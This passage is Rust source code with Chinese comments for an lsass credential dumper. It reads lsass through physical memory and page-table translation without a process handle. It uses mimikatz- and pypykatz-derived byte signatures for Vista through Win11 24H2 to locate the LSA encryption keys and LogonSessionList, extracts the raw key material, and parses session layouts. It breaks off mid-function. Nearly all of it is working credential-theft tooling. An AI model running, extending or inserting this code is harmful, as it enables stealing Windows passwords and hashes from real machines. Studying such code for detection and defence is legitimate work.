//! 基于 `crate::tool` 与 `crate::scan_mem_off` 的进程内存分析模块。
//!
//! 通用能力已整理至 `tool.rs`，包括：
//! - `tool::translate_va_with_dtb` / `tool::translate_va_with_dtb_details`：x86-64 PML4 四级页表转换
//! - `tool::translate_va_with_dtb_transition`：同上，但允许末级 PTE 处于 Transition 状态（页仍在物理内存）
//! - `tool::read_process_memory_by_dtb`：基于目标进程 DTB 的跨页虚拟内存读取
//! - `scan_mem_off::find_eprocess_by_active_links` / `scan_mem_off::translate_process_va_by_pid`
//!
//! `dump_lsass` 的流程（全程只读物理内存，不需要 lsass 的句柄）：
//! 1. 经 `ActiveProcessLinks` 定位 lsass 的 `EPROCESS` 与 `DirectoryTableBase`；
//! 2. 由 `EPROCESS.Peb` → `PEB.Ldr` 找到 `lsasrv.dll` / `wdigest.dll` 的基址；
//! 3. 在模块代码段按特征码定位全局变量（优先读磁盘文件，失败时回退到 lsass 内存映像）；
//! 4. 读出 `lsasrv!h3DesKey` / `hAesKey` / `KdfIV`，还原 `LsaUnprotectMemory`；
//! 5. 遍历 `lsasrv!LogonSessionList` 解析 msv1_0 凭据，遍历 `wdigest!l_LogSessList` 解析明文口令。

use std::cmp::Ordering;
use std::collections::HashSet;
use std::ffi::c_void;
use std::fs;
use std::iter::once;
use std::mem::size_of;
use std::path::PathBuf;
use std::ptr::{null, null_mut};

use crate::scan_mem_off::{FoundEprocess, find_eprocess_by_active_links};
use crate::tool::{
    PAGE_SIZE, PTR_SIZE, read_physical_memory, read_process_memory_by_dtb, read_u16_le, read_u32_le,
    read_u64_le, translate_va_with_dtb_transition,
};

/// 宽松内存读取回调：`read(va, size)` 恒返回 `size` 字节，无法翻译或读取的页以 0 填充。
type Reader<'a> = &'a dyn Fn(u64, usize) -> Option<Vec<u8>>;

/// 单次宽松读取的上限，兼作 `SizeOfImage` 的合理上限。
const MAX_READ: usize = 8 * 1024 * 1024;
const MAX_LIST_ENTRIES: usize = 256;
/// `UNICODE_STRING.MaximumLength` 的合理上限。
const MAX_USTR_LENGTH: usize = 0x1000;
const IMAGE_SCN_MEM_EXECUTE: u32 = 0x2000_0000;
const IMAGE_SCN_MEM_WRITE: u32 = 0x8000_0000;

// ----------------------------------------------------------------
// 目标进程访问与模块枚举
// ----------------------------------------------------------------

/// 目标进程的只读物理/分页内存访问上下文（封装 `EPROCESS` 信息与 `DirectoryTableBase`）。
#[derive(Debug, Clone)]
pub struct ProcessMemoryContext {
    pub info: FoundEprocess,
}

/// 目标进程中一个已加载模块的基本信息（来自 `LDR_DATA_TABLE_ENTRY`）。
#[derive(Debug, Clone)]
pub struct ModuleInfo {
    pub base: u64,
    pub size: u32,
    pub base_name: String,
    pub full_name: String,
}

impl ModuleInfo {
    /// 磁盘文件路径：`FullDllName`，缺失时退回 `%SystemRoot%\System32\<BaseDllName>`。
    fn path(&self) -> Option<PathBuf> {
        if !self.full_name.is_empty() {
            return Some(PathBuf::from(&self.full_name));
        }
        Some(PathBuf::from(std::env::var_os("SystemRoot")?).join("System32").join(&self.base_name))
    }
}

impl ProcessMemoryContext {
    /// 按进程名定位目标进程并构建基于 DTB 的内存访问上下文。
    pub fn open_by_name(image_name: &str) -> Result<Self, String> {
        let info = find_eprocess_by_active_links(None, Some(image_name))?;
        if info.directory_table_base == 0 {
            return Err(format!("进程 '{image_name}' 的 DirectoryTableBase 为 0"));
        }
        Ok(Self { info })
    }

    /// 按 PID 定位目标进程并构建基于 DTB 的内存访问上下文。
    pub fn open_by_pid(pid: u32) -> Result<Self, String> {
        let info = find_eprocess_by_active_links(Some(pid), None)?;
        if info.directory_table_base == 0 {
            return Err(format!("PID={pid} 的 DirectoryTableBase 为 0"));
        }
        Ok(Self { info })
    }

    /// 通过当前进程的 `DirectoryTableBase` 与 PML4 页表读取目标虚拟地址内存。
    pub fn read_va(&self, va: u64, size: usize) -> Result<Vec<u8>, String> {
        read_process_memory_by_dtb(self.info.directory_table_base, va, size)
    }

    pub fn pid(&self) -> u32 {
        self.info.pid
    }

    /// 宽松读取回调：按页翻译并读取目标进程虚拟内存，无法翻译或读取的页以 0 填充而不中断整体读取。
    /// 凭据所在的堆页可能被移出工作集，末级 PTE 处于 Transition 状态时仍按其 PFN 读取。
    pub fn lenient_reader(&self) -> impl Fn(u64, usize) -> Option<Vec<u8>> + '_ {
        let dtb = self.info.directory_table_base;
        move |va, size| {
            if size == 0 {
                return Some(Vec::new());
            }
            if size > MAX_READ || va.checked_add(size as u64).is_none() {
                return None;
            }
            let mut out = Vec::with_capacity(size);
            let mut offset = 0;
            while offset < size {
                let current = va + offset as u64;
                let chunk = (PAGE_SIZE - (current as usize & (PAGE_SIZE - 1))).min(size - offset);
                let page = translate_va_with_dtb_transition(dtb, current)
                    .ok()
                    .and_then(|pa| read_physical_memory(pa, chunk).ok())
                    .filter(|data| data.len() == chunk);
                match page {
                    Some(data) => out.extend_from_slice(&data),
                    None => out.resize(out.len() + chunk, 0),
                }
                offset += chunk;
            }
            Some(out)
        }
    }

    /// 定位目标进程的 `PEB`：优先使用扫描到的 `EPROCESS.Peb` 偏移，校验不过时回退为在 `EPROCESS` 内扫描。
    pub fn peb_address(&self, read: Reader) -> Result<u64, String> {
        let eprocess = self.info.eprocess_va as u64;
        let mut candidates = Vec::new();
        if let Some(offset) = self.info.peb_offset {
            candidates.extend(read(eprocess + offset as u64, PTR_SIZE).and_then(|buf| read_u64_le(&buf, 0)));
        }
        if let Some(buf) = read(eprocess, 0x800) {
            candidates.extend((0x100..buf.len() - PTR_SIZE).step_by(PTR_SIZE).filter_map(|offset| read_u64_le(&buf, offset)));
        }
        candidates
            .into_iter()
            .filter(|&peb| is_user_ptr(peb))
            .find(|&peb| ldr_of_valid_peb(read, peb).is_some())
            .ok_or_else(|| "未能定位有效的 PEB（EPROCESS.Peb 偏移未解析，且回退扫描失败）".to_string())
    }

    /// 经 `PEB.Ldr.InMemoryOrderModuleList` 枚举目标进程中已加载的模块。
    pub fn modules(&self, read: Reader) -> Result<Vec<ModuleInfo>, String> {
        let ldr = ldr_of_valid_peb(read, self.peb_address(read)?).ok_or("PEB.Ldr 校验失败")?;
        let head = ldr + 0x20;
        let mut current = read_ptr(read, head).ok_or("读取 InMemoryOrderModuleList 失败")?;
        let mut seen = HashSet::new();
        let mut modules = Vec::new();
        while current != head && is_user_ptr(current) && seen.insert(current) && seen.len() <= MAX_LIST_ENTRIES * 2 {
            // 缓冲区从 LDR_DATA_TABLE_ENTRY 起点读取（InMemoryOrderLinks 位于其 +0x10）：
            // +0x30 DllBase、+0x40 SizeOfImage、+0x48 FullDllName、+0x58 BaseDllName
            if let Some(entry) = read(current - 0x10, 0x70) {
                let string = |offset| ustr_at(&entry, offset).and_then(|us| us.read(read, true));
                if let (Some(base), Some(size)) = (read_u64_le(&entry, 0x30), read_u32_le(&entry, 0x40)) {
                    if is_user_ptr(base) && size != 0 {
                        modules.push(ModuleInfo { base, size, base_name: string(0x58).unwrap_or_default(), full_name: string(0x48).unwrap_or_default() });
                    }
                }
            }
            current = read_ptr(read, current).ok_or("读取 InMemoryOrderModuleList 失败")?;
        }
        if modules.is_empty() {
            Err("PEB.Ldr 中未枚举到任何模块".to_string())
        } else {
            Ok(modules)
        }
    }

    /// 在 `modules` 中按模块名查找模块（不区分大小写）。
    pub fn module(&self, read: Reader, name: &str) -> Result<ModuleInfo, String> {
        self.modules(read)?
            .into_iter()
            .find(|module| module.base_name.eq_ignore_ascii_case(name))
            .ok_or_else(|| format!("lsass 的模块列表中未找到 {name}"))
    }
}

/// 读取并校验 `PEB.Ldr` 指向的 `PEB_LDR_DATA`（x64：`Length == 0x58` 且 `Initialized == TRUE`）。
fn ldr_of_valid_peb(read: Reader, peb: u64) -> Option<u64> {
    let ldr = read_ptr(read, peb + 0x18).filter(|&ldr| is_user_ptr(ldr))?;
    let header = read(ldr, 8)?;
    (read_u32_le(&header, 0) == Some(0x58) && header.get(4) == Some(&1)).then_some(ldr)
}

/// `x64` 用户态指针的合法区间（不要求 8 字节对齐：字符串缓冲区可能任意对齐）。
fn is_user_ptr(addr: u64) -> bool {
    (0x1_0000..0x0000_7FFF_FFFF_FFFF).contains(&addr)
}

fn read_ptr(read: Reader, va: u64) -> Option<u64> {
    read_u64_le(&read(va, PTR_SIZE)?, 0)
}

/// 与 `UNICODE_STRING` / `ANSI_STRING` 同布局的计数字符串头。
#[derive(Debug, Clone, Copy)]
struct Ustr {
    length: u16,
    maximum_length: u16,
    buffer: u64,
}

fn ustr_at(buf: &[u8], offset: usize) -> Option<Ustr> {
    Some(Ustr {
        length: read_u16_le(buf, offset)?,
        maximum_length: read_u16_le(buf, offset + 2)?,
        buffer: read_u64_le(buf, offset + 8)?,
    })
}

impl Ustr {
    /// 空串，或字段自洽且缓冲区位于用户态。
    fn is_valid(&self) -> bool {
        self.length % 2 == 0
            && self.length <= self.maximum_length
            && self.maximum_length as usize <= MAX_USTR_LENGTH
            && (self.length == 0 || is_user_ptr(self.buffer))
    }

    fn is_empty(&self) -> bool {
        self.length == 0
    }

    /// 读取字符串内容；`utf16` 为假时按 ANSI 解释（如 msv1_0 的 `PRIMARY_STRING`）。
    fn read(&self, read: Reader, utf16: bool) -> Option<String> {
        if self.length == 0 {
            return Some(String::new());
        }
        let bytes = read(self.buffer, self.length as usize)?;
        Some(if utf16 { utf16_to_string(&bytes) } else { String::from_utf8_lossy(&bytes).into_owned() })
    }
}

fn utf16_to_string(bytes: &[u8]) -> String {
    String::from_utf16_lossy(&bytes.chunks_exact(2).map(|pair| u16::from_le_bytes([pair[0], pair[1]])).collect::<Vec<_>>())
        .split('\0')
        .next()
        .unwrap_or_default()
        .to_string()
}

// ----------------------------------------------------------------
// PE 映像与特征码定位
// ----------------------------------------------------------------

struct PeSection {
    va: usize,
    size: usize,
    /// 磁盘文件中的 `(PointerToRawData, SizeOfRawData)`。
    raw: (usize, usize),
    flags: u32,
}

/// 以 RVA 为下标的模块映像：磁盘文件按节映射后的布局，或目标进程内的原始映像。
struct PeImage {
    data: Vec<u8>,
    sections: Vec<PeSection>,
}

impl PeImage {
    /// 解析 PE32+ 头部，返回 `(SizeOfImage, 节表)`。
    fn headers(image: &[u8]) -> Result<(usize, Vec<PeSection>), String> {
        let nt = read_u32_le(image, 0x3C).ok_or("无效的 PE 文件")? as usize;
        let u16_at = |offset| read_u16_le(image, offset);
        if image.get(nt..nt + 4) != Some(b"PE\0\0") || u16_at(nt + 4) != Some(0x8664) || u16_at(nt + 24) != Some(0x20B) {
            return Err("仅支持 PE32+（x64）映像".to_string());
        }
        let size = read_u32_le(image, nt + 24 + 56).ok_or("PE 头被截断")? as usize;
        if size == 0 || size > MAX_READ {
            return Err(format!("SizeOfImage 异常: {size:#x}"));
        }
        let table = nt + 24 + u16_at(nt + 20).ok_or("PE 头被截断")? as usize;
        let sections = (0..u16_at(nt + 6).ok_or("PE 头被截断")? as usize)
            .map(|index| {
                let u32_at = |offset| read_u32_le(image, offset).map(|value| value as usize);
                let at = table + index * 40;
                Ok(PeSection {
                    size: u32_at(at + 8).ok_or("节表被截断")?,
                    va: u32_at(at + 12).ok_or("节表被截断")?,
                    raw: (u32_at(at + 20).ok_or("节表被截断")?, u32_at(at + 16).ok_or("节表被截断")?),
                    flags: read_u32_le(image, at + 36).ok_or("节表被截断")?,
                })
            })
            .collect::<Result<_, String>>()?;
        Ok((size, sections))
    }

    /// 读取磁盘上的 PE 文件并按节映射为以 RVA 为下标的映像。
    fn from_file(file: &[u8]) -> Result<PeImage, String> {
        let (size, sections) = Self::headers(file)?;
        let mut data = vec![0u8; size];
        let headers = file.len().min(size);
        data[..headers].copy_from_slice(&file[..headers]);
        for section in &sections {
            let (ptr, len) = section.raw;
            if let Some(source) = ptr.checked_add(len).and_then(|end| file.get(ptr..end)) {
                let copy = source.len().min(section.size).min(size.saturating_sub(section.va));
                if section.va < size {
                    data[section.va..section.va + copy].copy_from_slice(&source[..copy]);
                }
            }
        }
        Ok(PeImage { data, sections })
    }

    /// 用目标进程内已映射的映像字节构建（节内容已处于映射后的位置）。
    fn from_memory(data: Vec<u8>) -> Result<PeImage, String> {
        Ok(PeImage { sections: Self::headers(&data)?.1, data })
    }

    /// 可执行节在 `data` 中的下标区间；没有可执行节时为整个映像。
    fn exec_ranges(&self) -> Vec<(usize, usize)> {
        let mut ranges: Vec<_> = self
            .sections
            .iter()
            .filter(|section| section.flags & IMAGE_SCN_MEM_EXECUTE != 0)
            .filter_map(|section| {
                let (start, end) = (section.va.min(self.data.len()), (section.va + section.size.max(1)).min(self.data.len()));
                (end > start).then_some((start, end))
            })
            .collect();
        if ranges.is_empty() {
            ranges.push((0, self.data.len()));
        }
        ranges
    }

    /// `rva` 是否位于可写且不可执行的节（全局变量所在区域）。
    fn is_writable_data(&self, rva: usize) -> bool {
        self.sections.iter().any(|section| {
            section.va <= rva
                && rva < section.va + section.size.max(1)
                && section.flags & IMAGE_SCN_MEM_WRITE != 0
                && section.flags & IMAGE_SCN_MEM_EXECUTE == 0
        })
    }
}

/// 在所有可执行节中查找 `pattern`，返回各命中位置的 RVA。
fn find_pattern(image: &PeImage, pattern: &[u8]) -> Vec<usize> {
    let mut hits = Vec::new();
    for (start, end) in image.exec_ranges() {
        let haystack = &image.data[start..end];
        let mut offset = 0;
        while let Some(position) = haystack[offset..].windows(pattern.len()).position(|window| window == pattern) {
            hits.push(start + offset + position);
            offset += position + 1;
        }
    }
    hits
}

/// 解析映像中 `position + offset` 处的 RIP 相对 disp32；目标必须位于映像范围内。
fn rip_reference(base: u64, image: &PeImage, position: usize, offset: i32) -> Option<u64> {
    let disp_at = position.checked_add_signed(offset as isize)?;
    let rva = disp_at as i64 + 4 + read_u32_le(&image.data, disp_at)? as i32 as i64;
    (rva >= 0 && rva < image.data.len() as i64).then(|| base + rva as u64)
}

fn in_writable_data(base: u64, image: &PeImage, va: u64) -> bool {
    image.is_writable_data((va - base) as usize)
}

/// 依次在磁盘映像与内存映像上执行 `find`，返回首个成功的结果及其来源。
fn locate<T>(read: Reader, module: &ModuleInfo, find: impl Fn(&PeImage) -> Result<T, String>) -> Result<(T, &'static str), String> {
    if let Some(image) = module.path().and_then(|path| fs::read(path).ok()).and_then(|file| PeImage::from_file(&file).ok()) {
        if let Ok(value) = find(&image) {
            return Ok((value, "disk"));
        }
    }
    let image = PeImage::from_memory(read(module.base, module.size as usize).ok_or("读取模块映像失败")?)?;
    find(&image).map(|value| (value, "memory"))
}

// ----------------------------------------------------------------
// LSA 密钥：lsasrv!KdfIV / h3DesKey / hAesKey
// ----------------------------------------------------------------

/// `lsasrv!LsaUnprotectMemory` 所需的密钥材料。
#[derive(Debug, Clone, Default)]
pub struct LsaKeys {
    pub iv: Vec<u8>,
    pub des_key: Vec<u8>,
    pub aes_key: Vec<u8>,
    /// AES-CFB 的反馈位宽（8 或 128，其余取值按 128 处理）。`lsasrv.dll` 只设置 `ChainingModeCFB` 而不指定反馈长度，
    /// 实际位宽取决于系统 CNG 的默认行为；默认与参考实现一致为 128，由 msv1_0 凭据的结构校验计票（`CfbVotes`）修正。
    pub aes_cfb_bits: usize,
}

/// AES-CFB 反馈位宽的结构校验计票。
#[derive(Debug, Clone, Copy, Default)]
pub struct CfbVotes {
    pub bits128: usize,
    pub bits8: usize,
    /// 两种位宽都未通过结构校验的凭据数。
    pub failed: usize,
}

impl CfbVotes {
    /// 得票更多的位宽；没有票或票数相同时为 `None`。
    fn winner(&self) -> Option<usize> {
        match self.bits8.cmp(&self.bits128) {
            Ordering::Greater => Some(8),
            Ordering::Less => Some(128),
            Ordering::Equal => None,
        }
    }
}

/// 三处密钥全局变量在 lsass 中的地址，以及定位它们所用的特征与模块映像来源（`"disk"` 或 `"memory"`）。
#[derive(Debug, Clone)]
pub struct LsaKeyLocation {
    pub iv_va: u64,
    pub des_key_va: u64,
    pub aes_key_va: u64,
    pub signature: &'static str,
    pub source: &'static str,
}

const PAT_LSA_WNO8: &[u8] = &[0x83, 0x64, 0x24, 0x30, 0x00, 0x44, 0x8b, 0x4c, 0x24, 0x48, 0x48, 0x8b, 0x0d];
const PAT_LSA_WIN8: &[u8] = &[0x83, 0x64, 0x24, 0x30, 0x00, 0x44, 0x8b, 0x4d, 0xd8, 0x48, 0x8b, 0x0d];
const PAT_LSA_WN10: &[u8] = &[0x83, 0x64, 0x24, 0x30, 0x00, 0x48, 0x8d, 0x45, 0xe0, 0x44, 0x8b, 0x4d, 0xd8, 0x48, 0x8d, 0x15];

/// `LsaInitializeProtectedMemory` 中的特征码 `(特征码, KdfIV / h3DesKey / hAesKey 三处 disp32 相对特征码的偏移, 适用构建)`，
/// 取自 mimikatz `PTRN_WIN8_LsaInitializeProtectedMemory_KeyRef` 与 pypykatz `LSA_x64_*` 的并集。
const LSA_KEY_SIGS: &[(&[u8], i32, i32, i32, &str)] = &[
    (PAT_LSA_WN10, 71, -89, 16, "Win11 22H2+ / 24H2+"),
    (PAT_LSA_WN10, 58, -89, 16, "Win11 21H2-23H2"),
    (PAT_LSA_WN10, 67, -89, 16, "Win10 1809-21H2"),
    (PAT_LSA_WN10, 61, -73, 16, "Win10 1507-1803"),
    (PAT_LSA_WIN8, 62, -70, 23, "Win8 / 8.1"),
    (PAT_LSA_WIN8, 58, -62, 23, "Win8（更新版 msv1_0）"),
    (PAT_LSA_WNO8, 59, -61, 25, "Win7"),
    (PAT_LSA_WNO8, 63, -69, 25, "Vista"),
];

/// `KIWI_HARD_KEY`（`cbSecret` + 密钥数据）在 `BCRYPT_KEY` 对象中的候选偏移，按构建由新到旧。
const HARD_KEY_OFFSETS: [usize; 4] = [0x38, 0x3C, 0x28, 0x18];
/// 3DES 与 AES 的合法密钥长度；以密钥对象记录的 `cbSecret` 为准（lsasrv 在新构建上生成的是 16 字节的 AES-128 密钥）。
const DES_KEY_LENGTHS: [usize; 2] = [24, 16];
const AES_KEY_LENGTHS: [usize; 3] = [16, 32, 24];

/// 在 lsasrv 映像中定位 `KdfIV` / `h3DesKey` / `hAesKey` 的地址，仅做静态校验（三者须落在可写数据节内）。
fn lsa_key_references(base: u64, image: &PeImage) -> Vec<([u64; 3], &'static str)> {
    let mut references = Vec::new();
    for &(pattern, iv, des, aes, label) in LSA_KEY_SIGS {
        for position in find_pattern(image, pattern) {
            if let [Some(iv), Some(des), Some(aes)] = [iv, des, aes].map(|offset| rip_reference(base, image, position, offset)) {
                if [iv, des, aes].iter().all(|&va| in_writable_data(base, image, va)) {
                    references.push(([iv, des, aes], label));
                }
            }
        }
    }
    references
}

/// 沿 `BCRYPT_KEY_HANDLE`（标签 `"RUUU"`）→ `BCRYPT_KEY`（标签 `"KSSM"`）→ `KIWI_HARD_KEY` 取出密钥数据。
/// 两个标签都是 DWORD 多字符常量 `'UUUR'` / `'MSSK'`，小端存放后按字节读出。
fn bcrypt_key(read: Reader, ptr_va: u64, lengths: &[usize]) -> Option<Vec<u8>> {
    let handle = read_ptr(read, ptr_va).filter(|&handle| is_user_ptr(handle))?;
    let handle_buf = read(handle, 0x20)?;
    if handle_buf.get(4..8) != Some(b"RUUU") {
        return None;
    }
    let key = read_u64_le(&handle_buf, 0x10).filter(|&key| is_user_ptr(key))?;
    let key_buf = read(key, 0x80)?;
    if key_buf.get(4..8) != Some(b"KSSM") {
        return None;
    }
    HARD_KEY_OFFSETS.iter().find_map(|&offset| {
        let length = read_u32_le(&key_buf, offset)? as usize;
        let data = key_buf.get(offset + 4..offset + 4 + length)?;
        Some(data.to_vec()).filter(|_| lengths.contains(&length) && data.iter().any(|&byte| byte != 0))
    })
}

/// 读出 `lsasrv!LsaUnprotectMemory` 所需的三份密钥材料。
fn find_lsa_keys(read: Reader, base: u64, image: &PeImage) -> Result<(LsaKeys, LsaKeyLocation), String> {
    for ([iv_va, des_va, aes_va], signature) in lsa_key_references(base, image) {
        if let (Some(iv), Some(des_key), Some(aes_key)) = (
            read(iv_va, 16).filter(|iv| iv.iter().any(|&byte| byte != 0)),
            bcrypt_key(read, des_va, &DES_KEY_LENGTHS),
            bcrypt_key(read, aes_va, &AES_KEY_LENGTHS),
        ) {
            let location = LsaKeyLocation { iv_va, des_key_va: des_va, aes_key_va: aes_va, signature, source: "" };
            return Ok((LsaKeys { iv, des_key, aes_key, aes_cfb_bits: 128 }, location));
        }
    }
    Err("lsasrv.dll 中未能定位有效的 LSA 密钥（特征码未命中，或密钥句柄校验失败）".to_string())
}

// ----------------------------------------------------------------
// 登录会话：lsasrv!LogonSessionList
// ----------------------------------------------------------------

const PAT_LIST_24H2_A: &[u8] = &[0x45, 0x89, 0x34, 0x24, 0x8b, 0xfb, 0x45, 0x85, 0xc0, 0x0f];
const PAT_LIST_24H2_B: &[u8] = &[0x45, 0x89, 0x34, 0x24, 0x48, 0x8b, 0xfb, 0x45, 0x85, 0xc0, 0x0f];
const PAT_LIST_22H2_A: &[u8] = &[0x45, 0x89, 0x37, 0x4c, 0x8b, 0xf7, 0x8b, 0xf3, 0x45, 0x85, 0xc0, 0x0f];
const PAT_LIST_22H2_B: &[u8] = &[0x45, 0x89, 0x37, 0x49, 0x4c, 0x8b, 0xf7, 0x8b, 0xf3, 0x45, 0x85, 0xc0, 0x0f];
const PAT_LIST_2022: &[u8] = &[0x45, 0x89, 0x34, 0x24, 0x4c, 0x8b, 0xff, 0x8b, 0xf3, 0x45, 0x85, 0xc0, 0x74];
const PAT_LIST_WN6X: &[u8] = &[0x33, 0xff, 0x41, 0x89, 0x37, 0x4c, 0x8b, 0xf3, 0x45, 0x85, 0xc0, 0x74];
const PAT_LIST_1803: &[u8] = &[0x33, 0xff, 0x41, 0x89, 0x37, 0x4c, 0x8b, 0xf3, 0x45, 0x85, 0xc9, 0x74];
const PAT_LIST_1703: &[u8] = &[0x33, 0xff, 0x45, 0x89, 0x37, 0x48, 0x8b, 0xf3, 0x45, 0x85, 0xc9, 0x74];
const PAT_LIST_81: &[u8] = &[0x8b, 0xde, 0x48, 0x8d, 0x0c, 0x5b, 0x48, 0xc1, 0xe1, 0x05, 0x48, 0x8d, 0x05];
const PAT_LIST_7: &[u8] = &[0x33, 0xf6, 0x45, 0x89, 0x2f, 0x4c, 0x8b, 0xf3, 0x85, 0xff, 0x0f, 0x84];
const PAT_LIST_VISTA: &[u8] = &[0x33, 0xff, 0x45, 0x85, 0xc0, 0x41, 0x89, 0x75, 0x00, 0x4c, 0x8b, 0xe3, 0x0f, 0x84];
const PAT_LIST_2003: &[u8] = &[0x4c, 0x8b, 0xdf, 0x49, 0xc1, 0xe3, 0x04, 0x48, 0x8b, 0xcb, 0x4c, 0x03, 0xd8];

/// `(特征码, LogonSessionList 的引用, LogonSessionListCount 的 disp32 偏移, 适用构建)`，取自 mimikatz `LsaSrvReferences`
/// 与 pypykatz `MsvTemplate` 的并集。引用为 `(相对特征码的字节偏移, 是否为映像相对立即数)`：24H2+ 是 `lea rdx,[r13+disp32]`，
/// 其中 `r13` 即模块基址；其余是 RIP 相对 disp32。同一特征码在不同构建上引用不同变量，全部作为候选交由运行时校验。
const LOGON_LIST_SIGS: &[(&[u8], (i32, bool), i32, &str)] = &[
    (PAT_LIST_24H2_A, (34, true), -16, "Win11 24H2+"),
    (PAT_LIST_24H2_B, (34, true), -16, "Win11 24H2+"),
    (PAT_LIST_22H2_A, (27, false), -4, "Win11 22H2 / 23H2"),
    (PAT_LIST_22H2_B, (27, false), -4, "Win11 22H2 / 23H2"),
    (PAT_LIST_2022, (24, false), -4, "Win11 21H2 / Server 2022"),
    (PAT_LIST_WN6X, (23, false), -4, "Win10 1903-21H2 / Server 2019"),
    (PAT_LIST_1803, (23, false), -4, "Win10 1803"),
    (PAT_LIST_1703, (23, false), -4, "Win10 1703"),
    (PAT_LIST_WN6X, (16, false), -4, "Win8 / 8.1 / Win10 1507-1607"),
    (PAT_LIST_81, (36, false), -6, "Win8.1"),
    (PAT_LIST_7, (19, false), -4, "Win7"),
    (PAT_LIST_VISTA, (21, false), -4, "Vista"),
    (PAT_LIST_2003, (-4, false), -45, "XP / Server 2003"),
];

/// 在 lsasrv 映像中定位 `LogonSessionList` / `LogonSessionListCount` 的候选地址 `(列表, 计数, 特征)`，仅做静态校验。
fn logon_list_candidates(base: u64, image: &PeImage) -> Vec<(u64, u64, &'static str)> {
    let mut candidates = Vec::new();
    for &(pattern, (list, image_relative), count, label) in LOGON_LIST_SIGS {
        for position in find_pattern(image, pattern) {
            let in_data = |va: &u64| in_writable_data(base, image, *va);
            let list_ptr = position.checked_add_signed(list as isize).and_then(|at| {
                if image_relative {
                    Some(base + read_u32_le(&image.data, at)? as u64)
                } else {
                    rip_reference(base, image, position, list)
                }
            }).filter(in_data);
            let count_ptr = rip_reference(base, image, position, count).filter(in_data);
            if let Some(list_ptr) = list_ptr {
                if !candidates.iter().any(|&(existing, _, _)| existing == list_ptr) {
                    candidates.push((list_ptr, count_ptr.unwrap_or(0), label));
                }
            }
        }
    }
    candidates
}

/// 登录会话结构各字段的偏移（mimikatz `KIWI_MSV1_0_LIST_*` 的 x64 布局）。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct SessionLayout {
    pub label: &'static str,
    pub luid: usize,
    pub user: usize,
    pub domain: usize,
    pub logon_type: usize,
    pub session: usize,
    pub logon_time: usize,
    pub logon_server: usize,
    pub credentials: usize,
}

/// 自动探测出的布局所用的标签。
const LAYOUT_DETECTED_LABEL: &str = "自动探测（未知构建）";

/// 按构建由新到旧排列。
const SESSION_LAYOUTS: &[SessionLayout] = &[
    SessionLayout { label: "24H2（新 LCU）/ 25H2+", luid: 0x70, user: 0xA0, domain: 0xB0, logon_type: 0xE8, session: 0xF8, logon_time: 0x100, logon_server: 0x108, credentials: 0x118 },
    SessionLayout { label: "24H2", luid: 0x70, user: 0x98, domain: 0xA8, logon_type: 0xE0, session: 0xF0, logon_time: 0xF8, logon_server: 0x100, credentials: 0x110 },
    SessionLayout { label: "8.1 - 23H2", luid: 0x70, user: 0x90, domain: 0xA0, logon_type: 0xD8, session: 0xE8, logon_time: 0xF0, logon_server: 0xF8, credentials: 0x108 },
    SessionLayout { label: "Win8", luid: 0x70, user: 0x80, domain: 0x90, logon_type: 0xC8, session: 0xD8, logon_time: 0xE0, logon_server: 0xE8, credentials: 0xF0 },
    SessionLayout { label: "Win7（更新版 msv1_0）", luid: 0x70, user: 0x90, domain: 0xA0, logon_type: 0xC8, session: 0xE8, logon_time: 0xF0, logon_server: 0xF8, credentials: 0x108 },
    SessionLayout { label: "Win7", luid: 0x70, user: 0x80, domain: 0x90, logon_type: 0xB8, session: 0xD8, logon_time: 0xE0, logon_server: 0xE8, credentials: 0xF0 },
    SessionLayout { label: "Vista", luid: 0x70, user: 0x80, domain: 0x90, logon_type: 0xB8, session: 0xC0, logon_time: 0xC8, logon_server: 0xD0, credentials: 0xE0 },
    SessionLayout { label: "XP / Server 2003", luid: 0x10, user: 0x18, domain: 0x28, logon_type: 0x50, session: 0x54, logon_time: 0x58, logon_server: 0x60, credentials: 0x70 },
];

const SESSION_READ_SIZE: usize = 0x200;

/// `FILETIME` 高 32 位对应 1601 年起的秒数，限定在约 1601..=2086 年以排除随机数据。
fn filetime_plausible(filetime: u64) -> bool {
    (filetime >> 32) <= 0x0220_0000
}

impl SessionLayout {
    /// 会话结构缓冲区是否符合该布局：链表指针、登录类型、会话号、`FILETIME`、`LogonServer`、凭据链表指针
    /// 与用户名/域名全部自洽。登录类型是取值很小的枚举，上限留出余量以免未知构建新增类型时把会话整体丢弃。
    fn matches(&self, buf: &[u8]) -> bool {
        let u32_at = |offset| read_u32_le(buf, offset);
        let ustr_ok = |offset| ustr_at(buf, offset).is_some_and(|us| us.is_valid());
        buf.len() >= self.credentials + 8
            && [read_u64_le(buf, 0), read_u64_le(buf, 8)].iter().all(|ptr| ptr.is_some_and(|ptr| is_user_ptr(ptr)))
            && matches!(u32_at(self.luid + 4), Some(0..=0xFFFF))
            && matches!(u32_at(self.logon_type), Some(0..=0xFF))
            && matches!(u32_at(self.session), Some(0..=0xFFFF))
            && read_u64_le(buf, self.logon_time).is_some_and(filetime_plausible)
            && ustr_ok(self.logon_server)
            && read_u64_le(buf, self.credentials).is_some_and(|ptr| ptr == 0 || is_user_ptr(ptr))
            && match (ustr_at(buf, self.user), ustr_at(buf, self.domain)) {
                (Some(user), Some(domain)) => user.is_valid() && domain.is_valid() && !(user.is_empty() && domain.is_empty()),
                _ => false,
            }
    }

    /// 次要评分：`LogonType` 落在已知的登录类型区间（Interactive..CachedUnlock）。
    fn has_known_logon_type(&self, buf: &[u8]) -> bool {
        matches!(read_u32_le(buf, self.logon_type), Some(2..=13))
    }
}

/// 选出与会话缓冲区匹配最多的布局；平局时取 `LogonType` 更合理者，再平局取顺序靠前者。
/// 先在表中的已知布局里选（与 build 号最接近的排最前）；全部失配时回退为由缓冲区归纳出的候选，
/// 以便在微软再次调整会话结构的新构建上仍能工作。
fn select_session_layout(buffers: &[Vec<u8>], build: u32) -> Option<SessionLayout> {
    let pick = |candidates: Vec<SessionLayout>| {
        // max_by_key 在并列时取最后一个元素，先反转使顺序靠前者优先
        candidates
            .into_iter()
            .rev()
            .max_by_key(|layout| {
                (
                    buffers.iter().filter(|buf| layout.matches(buf)).count(),
                    buffers.iter().filter(|buf| layout.has_known_logon_type(buf)).count(),
                )
            })
            .filter(|layout| buffers.iter().any(|buf| layout.matches(buf)))
    };
    let preferred = match build {
        26100.. => 0,
        9600.. => 2,
        9200.. => 3,
        7600.. => 4,
        6000.. => 6,
        _ => 7,
    };
    let known: Vec<SessionLayout> = once(preferred)
        .chain((0..SESSION_LAYOUTS.len()).filter(|&index| index != preferred))
        .map(|index| SESSION_LAYOUTS[index])
        .collect();
    pick(known).or_else(|| {
